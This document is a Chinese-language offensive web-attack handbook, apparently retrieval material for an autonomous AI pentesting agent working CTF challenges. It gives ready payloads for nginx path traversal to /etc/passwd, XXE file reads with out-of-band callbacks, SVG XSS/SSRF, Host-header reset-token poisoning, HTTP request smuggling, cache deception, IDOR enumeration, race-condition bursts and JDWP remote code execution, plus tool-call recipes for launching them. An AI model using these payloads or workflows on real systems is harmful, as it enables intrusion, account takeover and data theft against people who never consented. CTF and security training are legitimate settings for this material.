# Web 框架解析差异与特殊协议兵器库（web_frameworks_and_parsers）

本手册供 `search_docs` 按需检索，覆盖 Nginx 解析差异、XML/SOAP/GraphQL/SVG 协议漏洞、PHP 弱类型、验证码与并发越权。每节自成完整闭环，可直接指导工具参数与测试顺序。

## Nginx off-by-slash 静态目录穿越（nginx off-by-slash alias traversal）
`alias` 未以 `/` 结尾时，`/static../` 可穿越到上级目录（Unlogic nginx 类）：探测 `GET /static../etc/passwd`、`/static../app.py`、编码变体 `%2e%2e`、双写 `..//`。确认 alias 配置差异后逐层上跳读配置/密钥/源码；命中即用 `code_inspect read_lines` 精读拿到的文件，Flag 常直接藏在源码注释或配置里。

## Nginx 路径规范化与头覆盖（nginx path normalization X-Original-URL）
前端鉴权只挡明文路径的场景：用 `..;/`（路径参数分号截断）、`/admin/.`、`/admin/..;/admin/`、大小写与尾部斜杠变体绕过 location 匹配；`X-Original-URL`/`X-Rewrite-URL` 头覆盖后端路由（`GET /x X-Original-URL: /admin`）。用 `batch_probe fuzz_payloads` 把上述变体一次并发测完对比状态码，命中 200 的管理接口直接打。

## Host 头注入与反代绕过（host header injection reverse proxy）
Host 头可控时测：密码重置链接投毒（`Host: evil` 使重置链接指向回调域名，配 `callback_listener` 收 token）、缓存投毒（`X-Forwarded-Host` 注入恶意 JS 源）、绝对 URL 重定向（`Host: internal` 探内网面板）。注意同时改 `X-Forwarded-Host`/`X-Forwarded-For` 变体，逐项观察响应差异。

## SOAP XXE 与 XML 实体（SOAP XXE XML entity injection）
SOAP 端点（`?wsdl` 探测）：信封标签闭合注入 XPath/XML 注入；XXE 用 `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>` 回显读文件，带外用 `<!ENTITY e SYSTEM "http://<回调>/x">` 配 `callback_listener`；`Content-Type: application/xml` 转换绕过 JSON-only 校验。盲 XXE 逐层试参数实体与 UTF-7 编码变体。

## GraphQL 内省与批量越权（GraphQL introspection alias batching）
`POST /graphql` 发 `{"query":"{__schema{types{name fields{name}}}}"}` 内省拿全模型；别名批量（多个同名字段合并绕过速率限制/只取第一条的校验）；参数越权（改 `id`/`userId` 枚举他人对象）；`__typename` 探测隐藏类型。用 `batch_probe` 或 `python_exec` 脚本化内省结果梳理后逐字段试 IDOR。

## SVG 上传注入（SVG upload script entity）
上传点允许 SVG 时：内嵌 `<script>` XSS（配 `callback_listener` 或 `browser_inspect` 验证 Bot）、XML 实体读文件（`<!ENTITY xxe SYSTEM "file:///etc/passwd">` 配合 `<text>&xxe;</text>` 回显）、外链 SSRF（`<image href="http://<回调>/">`）。与上传后缀/MIME/内容三层校验绕过顺序联动（见 web_patterns LFI 上传链）。

## WordPress PHP 弱类型与魔术（WordPress PHP weak type magic）
PHP 弱类型：`0e` MD5 科学计数碰撞（`240610708`/`QNKCDZO` 等）、数组传入绕过 `strcmp`/`md5`/`sha1`（`param[]=x`）、`json_decode` 后 `true == "任意串"` 布尔绕过。WordPress：插件枚举（`/wp-json/wp/v2/users` 用户名泄露、`xmlrpc.php` 爆破、`?rest_route=` 信息泄露）、常见插件已知 CVE 查 `search_docs`。综合用 `batch_probe fuzz_payloads` 批量试弱类型载荷。

## 简单图形验证码绕过与 OCR（captcha bypass OCR pytesseract）
先测逻辑缺陷：不传 captcha 参数、传空串、复用旧验证码（同一会话重放）、响应头/Cookie/HTML 注释泄露明文、验证码校验与业务解耦（改 `captcha=1` 布尔）。标准图片验证码：`python_exec` 用 `PIL` 灰度+二值化预处理后 `pytesseract.image_to_string` OCR 识别并自动提交（脚本 `save_name` 复用）；干扰线多的先降噪再识别。

## 多用户越权与并发竞态（IDOR auth_sessions race_burst TOCTOU race condition）
用 `http_client(session_name="user1")`、`http_client(session_name="user2")` 分别登录建双罐（`auth_sessions` 是黑板 section 不是工具：罐建好后用 `query_ledger(section="auth_sessions")` 核对两罐已落）：所有对象 ID/订单号/账户地址交叉重放测水平越权；试 `X-User-Id`/`role`/`is_admin` 头与参数测垂直越权。竞态用 `batch_probe(action="race_burst", burst=20, session_name="user1")` 瞬时并发打余额扣减/优惠券核销/管理员审批（Trading Platform/Pay me Back 类），观察状态分布里非 200 或长度差异组（响应聚类会标出异常组）。

## 请求走私与缓存欺骗（request smuggling CL TE cache deception）
判定入口：存在前置代理/CDN（`Via`/`X-Cache: HIT`/响应头 `CF-Cache`）时测 CL/TE 不一致。探测载荷（`http_client` 用 raw 请求，`bash_exec` 调 `curl --http1.1 -H "Transfer-Encoding: chunked"`）：CL.TE `Content-Length: 6` + `0\r\n\r\nX`，TE.CL 反之；命中信号：响应 `400`/超时/下一个请求串染（追加请求出现在响应体）。`batch_probe fuzz_payloads` 不支持 raw，走私探测用 `python_exec` 裸 socket 逐对变体（CL+TE、TE+TE 折叠、`Transfer-Encoding: xchunked` 混淆、`Content-Length: 5, 5` 重复）。走私升级：把「毒请求」前缀注入到下一用户请求——前端 `GET /static/` 后吞掉 body，后端解析出 `/admin` 响应给受害者。缓存欺骗（Web Cache Deception）：`GET /profile/flag.css`、`/settings/nonexistent.js`——静态后缀让 CDN 按文件缓存而路由仍返回个人数据，`curl -sI` 看 `X-Cache: HIT` 后无会话复取同 URL 若回带他人数据即命中。判定：串染响应/缓存读出 `flag`；3 变体（CL.TE/TE.CL/TE 混淆）均 200 一致记 `rule_out`。

## 非 HTTP 协议与端口先核实（telnet IAC negotiation JDWP handshake binary RPC protocol probe raw socket）
场景：description 里的端口与实例实际监听不一致、或端口跑的根本不是 HTTP——先核实再打，防错端口假地址误导。判定方法全部 `python_exec` 裸 socket（`timeout_sec<=120`）：① **Telnet**：连上先收 IAC 协商字节（`\xff\xfb`/`\xff\xfd` 开头，即 255+WILL/DO），或回显即 Telnet/BBS 类——发命令需先回 `IAC DO x` 序列或直接回车探 banner；`batch_probe`/`http_client` 对此无效，必须 socket 收发。② **JDWP**（Java 调试端口 5005/8000）：发握手 `JDWP-Handshake`（14 字节 ASCII），对端**原样回 `JDWP-Handshake`** 即命中 → 后续按 JDWP 报文格式发 `id?flags?cmdset?cmd` 序列可 `VirtualMachine/ClassesBySignature`、断点求值执行任意 Java（Expression-Command `invokestatic`，flag 直接读）。③ **RPC/自定义二进制协议**：发 4 个 `\x00` 或全零定长包头看是否回包/断连，包长与结构体对齐（4/8 字节）是 RPC 概率大；抓第一个响应字节比对 length 字段（大端/小端）再拼后续包。④ 端口回空/乱码：再试 `\r\n`、TLS ClientHello 探针分流。核实结论（协议名+首个响应 hex）记 `fact` 后再选打法。**脚本化探测纪律**：所有握手/首包探测写成一次性 `python_exec` 脚本（socket + 显式 `settimeout` + `recv(256)` 判头），同一协议连续 2 次无响应换探测字面量（TLS ClientHello / HTTP OPTIONS / 全零包）再判；禁止在交互式 telnet/nc 会话里人肉试探（bash_exec 超时会话即断）。

## AI 编排引擎与异常 500/软 404 基线差异分析（soft 404 baseline anomaly 500 LLM orchestration engine noise filter）
打动态应用（AI Agent 编排/对话引擎/任务队列类 Web）前先建噪声基线：用 `batch_probe fuzz_payloads` 或 `python_exec` 连发 3~5 个确定不存在的路径（`/definitely_no_1`..）记录基线三元组（状态码、响应长度、特征词如 `model not found`/`internal error`）。后续所有探测只认**与基线的差异**：状态码 200 vs 基线 500、长度 ±15%、出现新关键词（stack/flag/sql）——与基线完全相同的响应当噪声丢弃，避免把"该应用对所有输入都吐 500"误判为命中（run-69885 类失分主因）。LLM 编排引擎常见额外信号：`/completions`、`/messages`、`/sessions`、SSE 流式响应（`text/event-stream`）、GraphQL/WS 升级——遇到 500 里带模型名/框架名（`langchain`/`llama`/`agent`）即抽出来 `search_docs(mode="advisory")` 查组件漏洞。软 404 特征：状态码 404 但 body 回首页/搜索页 → 用 body hash 比对而非状态码判定。

## 现代 AI/中台服务分诊树（comfyui 8188 gradio 7860 dify nextjs 3000 hugegraph 8080 jdwp 5005 服务指纹 triage）
端口→服务先核实（版本/真实开放端口/可控入口），再按 cve_advisories 节选路，每项一行：指纹信号→首探命令→常见高危点。ComfyUI :8188：`GET /system_stats` 定版本 → 未鉴权自定义节点接口/workflow 字段注入 → 查 cve_advisories。Gradio :7860：`GET /config` 返回内部 API 路径与 queue → `api/file?file=` / `call/queue` 越权。Dify :3000：`/console/api/setup`、`/v1` 未授权接口与 token 复用。Next.js :3000：middleware 头 `x-middleware-subrequest` 版本绕过（advisory 节）。图数据库/HugeGraph :8080：`POST /gremlin` 未授权遍历/写图 → 命令式后端回显。运维调度台 :10086：非 HTTP 先 `python_exec` socket 读首包（banner/协议头）。中台 :8443：`curl -sk` 看 Tomcat/面板指纹。:5005 JDWP：发握手 `JDWP-Handshake` 收同串 → 用 JDWP 远程调试执行任意代码（Java 环境直接断进 JVM）。**Java 字节码排查备选**（镜像缺 jawa/javatools/javap 时）：`python_exec` 用 `zipfile` 解包 JAR/class + `struct` 解析常量池字符串/字段名摘要（javatools/CFR/procyon 均未实装，不得引用），卡 ModuleNotFoundError 即换此路径不重试 pip。

## 现代 Web/AI 框架 403 诊断流程（framework 403 diagnosis single-variable header content-type origin differ）
纯离线排查顺序（镜像仅 curl/httpx/已注册工具）：① **先查服务内置**：`code_inspect search`（`403|forbidden|denied|middleware|allowlist|CORS|csrf|origin`）看鉴权/中间件配置与路由表（`/actuator/mappings`、`/docs`、`@router`），服务端往往自带豁免头或 debug 路由——比盲测变体更快；② **重启后等 8~10 秒**再探测（服务冷启动/模型加载未完成时的 403/503 是假信号）；③ **单变量差分**：`python_exec` httpx 固定其余参数，一次只变一个维度——请求头逐个加（`X-Original-URL`、`X-Forwarded-For: 127.0.0.1`、`X-Forwarded-Host`）、`Content-Type` 三态（`application/json`/`application/x-www-form-urlencoded`/`text/plain`）、`Origin` 三值（无 Origin/目标同源 `http://<TARGET_HOST>`/`http://localhost`），记录状态码+长度矩阵，命中 200/新长度组即定位放行维度；④ 成功判定：差分后该请求稳定返回 200 且 body 含业务数据（非软 404 页）→ 记 `fact`（命中维度+最小请求）再重放收 Flag；⑤ 停损：全维度矩阵无差异（两组状态码完全一致）连续 2 轮 → `rule_out` 头/类型路线，转查 IP 信任/网段（host 换 `127.0.0.1`）或源码鉴权逻辑，禁止把 24 变体×全维度笛卡尔积盲扫。

## 竞态进阶与 IDOR 自动化（race condition last byte sync IDOR automation batch_probe）
`race_burst` 局限在同步屏障齐射时补 `python_exec` 单 socket 26 字节 last-byte 同步法：打开 N 个 TCP 连接只留最后一个字节不发，计时到点用 select/线程同时发尾字节，比 race_burst 齐射更贴单包竞态（TFO/多包竞态题）。竞态目标族：双花（转账/提现）、限购（领券一次）、验证码单次消费、密码重置 token 单次使用——`burst` 逐步加到 20~30，观察响应差异组（G1..G6）里出现「两次成功」即命中，配合 `batch_probe race_burst` 状态分布交叉验证。IDOR 自动化骨架：`http_client(session_name="user1")`/`(session_name="user2")` 建双罐（`auth_sessions` 为黑板 section，勿当工具调；`query_ledger(section="auth_sessions")` 核对）后 `python_exec` 遍历 id 1~500：用 `httpx` 同时带两罐 Cookie 对对象 GET 对比响应，`user2` 罐拿到 `user1` 数据/200 即水平越权命中；`batch_probe fuzz_payloads` 不能带双会话，IDOR 枚举必须脚本（`save_name` 复用）。响应差异判据：状态码 + body 长度 + 关键字段（`username`/`email`）出现他人值。成功判定：非本人对象 200 且内容含他者标识；3 轮并发无差异组记 `rule_out` 换参数位（header/cookie 值直接当 id 用）。
